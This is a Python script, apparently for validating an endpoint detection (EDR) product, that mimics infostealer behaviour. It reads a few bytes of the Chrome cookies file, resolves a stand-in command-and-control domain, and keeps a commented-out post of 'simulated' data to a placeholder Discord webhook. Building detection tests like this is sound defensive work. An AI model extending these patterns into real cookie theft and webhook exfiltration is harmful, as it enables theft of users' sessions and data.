
import os
import socket
import time
import requests

# Simulated malicious configuration
SUSPICIOUS_WEBHOOK = "https://discord.com/api/webhooks/1234567890/ABCDEF"
FAKE_C2_DOMAIN = "algum_servidor_de_comando_e_controle.com"

def simulate_network_exfiltration():
    """Simulates an outbound connection to a suspicious domain."""
    print(f"[*] Simulating network exfiltration to {FAKE_C2_DOMAIN}...")
    try:
        # Just attempt a DNS lookup and a simple connection attempt
        # This will trigger the EDR's network monitor
        socket.gethostbyname(FAKE_C2_DOMAIN)
        # requests.post(SUSPICIOUS_WEBHOOK, json={"content": "Simulated data exfiltration"})
    except Exception as e:
        print(f"  [!] Network simulation info: {e}")

def simulate_file_access():
    """Simulates accessing a sensitive file."""
    # We will target a simulated path or an actual chrome path if it exists
    chrome_cookies_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Cookies")
    
    print(f"[*] Simulating access to sensitive file: {chrome_cookies_path}")
    if os.path.exists(chrome_cookies_path):
        try:
            with open(chrome_cookies_path, "rb") as f:
                f.read(10)
            print("  [+] Read successful.")
        except Exception as e:
            print(f"  [!] File access failed: {e}")
    else:
        print("  [?] Chrome cookies path not found on this system.")

def simulate_keylogging_behavior():
    """Simulates a process name that looks like a keylogger."""
    # Note: We can't easily change our own process name without OS-specific calls
    # but the EDR keylog_detector.py looks for certain keywords in names.
    print("[*] Note: To test keylogger detection, rename this script to 'keylog_stealer.py' and run it.")

if __name__ == "__main__":
    print("\n--- ☣️  THREAT SIMULATION SCRIPT ---")
    print("This script simulates activities for EDR validation.\n")
    
    simulate_file_access()
    time.sleep(2)
    simulate_network_exfiltration()
    
    print("\n--- Simulation Complete. Check EDR console for alerts. ---")
